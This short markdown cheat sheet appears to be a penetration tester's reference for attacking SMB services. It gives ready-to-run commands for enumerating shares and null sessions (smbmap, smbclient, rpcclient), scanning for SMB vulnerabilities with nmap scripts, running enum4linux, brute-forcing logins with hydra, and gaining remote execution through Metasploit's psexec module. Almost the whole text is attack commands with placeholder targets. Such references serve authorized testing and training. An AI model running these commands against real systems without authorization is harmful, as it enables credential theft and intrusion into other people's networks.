# SMB
List Shares:
+ `smbmap -H <IP>`
+ `echo exit | smbclient -L \\\\<IP>`
+ `nmap --script smb-enum-share -p139,445 <IP>`

NULL Sessions:
+ `smbmap -H <IP>`
+ `rpcclient -U "" -N <IP>`
+ `smbclient \\\\<IP>\\<Share Name>`

Scan for vulnerabilities:
`nmap --script smb-vuln* -p139,445 <IP>`

Full scan:
`enum4linux -a <IP>

Brute Force:
`hydra -L <USER_LIST> -P <PASS_LIST> <IP> smb`

PsExec (requires username and password):
+ `msfconsole -q -x "use windows/smb/psexec;set RHOSTS <IP>; set SMBDomain <DOMAIN, I.e. WORKGROUP>;set SMBUser <username>; set SMBPass <password>; run"`
+ `msfconsole -q -x "use windows/smb/psexec;set RHOSTS <IP>; set SMBDomain <DOMAIN>;set SMBUser <username>; set SMBPass <password>; run"`

